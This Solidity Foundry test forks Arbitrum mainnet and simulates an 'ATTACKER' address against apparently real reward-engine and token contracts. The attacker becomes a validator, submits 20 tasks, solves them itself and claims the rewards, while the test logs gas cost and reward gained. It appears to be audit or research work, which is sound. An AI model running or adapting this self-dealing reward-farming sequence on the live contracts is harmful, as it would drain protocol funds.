// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;
interface Vm { function createSelectFork(string calldata,uint256) external returns(uint256); function prank(address) external; function startPrank(address) external; function stopPrank() external; function warp(uint256) external; function roll(uint256) external; function mockCall(address,bytes calldata,bytes calldata) external; }
interface IERC20 { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); }
interface IEngine {
 struct Validator{uint256 staked;uint256 since;address addr;}
 function validators(address) external view returns(Validator memory);
 function getValidatorMinimum() external view returns(uint256);
 function getReward() external view returns(uint256);
 function validatorDeposit(address,uint256) external;
 function bulkSubmitTask(uint8,address,bytes32,uint256,bytes calldata,uint256) external;
 function prevhash() external view returns(bytes32);
 function generateIPFSCID(bytes calldata) external pure returns(bytes memory);
 function generateCommitment(address,bytes32,bytes calldata) external pure returns(bytes32);
 function signalCommitment(bytes32) external;
 function bulkSubmitSolution(bytes32[] calldata,bytes[] calldata) external;
 function claimSolution(bytes32) external;
 function totalHeld() external view returns(uint256);
 function getPsuedoTotalSupply() external view returns(uint256);
 function veRewards() external view returns(uint256);
 function accruedFees() external view returns(uint256);
 function submitContestation(bytes32) external;

}
contract BulkFreshTest {
 Vm constant vm=Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
 address constant ENGINE=0x9b51Ef044d3486A1fB0A2D55A6e0CeeAdd323E66;
 address constant AIUS=0x4a24B101728e07A52053c13FB4dB2BcF490CAbc3;
 bytes32 constant MODEL1=0xa473c70e9d7c872ac948d20546bc79db55fa64ca325a4b229aaffddb7f86aae0;
 address constant ATTACKER=address(0xA11CE);
 event log_named_uint(string key,uint256 val);
 function setUp() public { vm.createSelectFork("https://arb1.arbitrum.io/rpc",537958746); }
 function test_controls() public {
   emit log_named_uint("pin",block.number);
   emit log_named_uint("reward",IEngine(ENGINE).getReward());
   emit log_named_uint("pseudo",IEngine(ENGINE).getPsuedoTotalSupply());
   emit log_named_uint("totalHeld",IEngine(ENGINE).totalHeld());
   emit log_named_uint("veRewards",IEngine(ENGINE).veRewards());
   emit log_named_uint("accruedFees",IEngine(ENGINE).accruedFees());
   bool ok=true; vm.prank(ATTACKER);
   try IEngine(ENGINE).submitContestation(bytes32(uint256(1))) { ok=true; } catch { ok=false; }
   emit log_named_uint("contestation_allowed",ok?1:0);
   require(!ok,"contestation unexpectedly allowed");
   emit log_named_uint("router_dust",IERC20(AIUS).balanceOf(0xecAba4E6a4bC1E3DE3e996a8B2c89e8B0626C9a1));
 }
 function test_bulk20() public {
   vm.prank(ENGINE); require(IERC20(AIUS).transfer(ATTACKER,1000e18));
   vm.mockCall(address(100),abi.encodeWithSignature("arbBlockNumber()"),abi.encode(block.number));
   uint256 n=20;
   bytes memory input=bytes("batch-input");
   bytes32[] memory ids=new bytes32[](n); bytes[] memory cids=new bytes[](n);
   vm.startPrank(ATTACKER);
   IERC20(AIUS).approve(ENGINE,type(uint256).max);
   IEngine(ENGINE).validatorDeposit(ATTACKER,800e18);
   uint256 g0=gasleft();
   bytes32 p=IEngine(ENGINE).prevhash();
   IEngine(ENGINE).bulkSubmitTask(0,ATTACKER,MODEL1,3500000000000000,input,n);
   bytes memory cid=IEngine(ENGINE).generateIPFSCID(input);
   for(uint256 i=0;i<n;i++){
     ids[i]=keccak256(abi.encode(ATTACKER,p,MODEL1,3500000000000000,cid));
     p=ids[i];
     cids[i]=abi.encodePacked("cid-",i);
     IEngine(ENGINE).signalCommitment(IEngine(ENGINE).generateCommitment(ATTACKER,ids[i],cids[i]));
   }
   uint256 gSubmit=g0-gasleft();
   vm.roll(block.number+1); vm.mockCall(address(100),abi.encodeWithSignature("arbBlockNumber()"),abi.encode(block.number));
   uint256 g1=gasleft();
   IEngine(ENGINE).bulkSubmitSolution(ids,cids);
   uint256 gSolve=g1-gasleft();
   vm.stopPrank();
   vm.warp(block.timestamp+3601);
   vm.roll(block.number+1); vm.mockCall(address(100),abi.encodeWithSignature("arbBlockNumber()"),abi.encode(block.number));
   uint256 wb=IERC20(AIUS).balanceOf(ATTACKER);
   uint256 g2=gasleft();
   vm.startPrank(ATTACKER);
   for(uint256 i=0;i<n;i++) IEngine(ENGINE).claimSolution(ids[i]);
   vm.stopPrank();
   uint256 gClaim=g2-gasleft();
   uint256 wa=IERC20(AIUS).balanceOf(ATTACKER);
   emit log_named_uint("n",n);
   emit log_named_uint("gSubmit",gSubmit);
   emit log_named_uint("gSolve",gSolve);
   emit log_named_uint("gClaim",gClaim);
   emit log_named_uint("gTotal",gSubmit+gSolve+gClaim);
   emit log_named_uint("walletOwnerReward",wa-wb);
 }
}
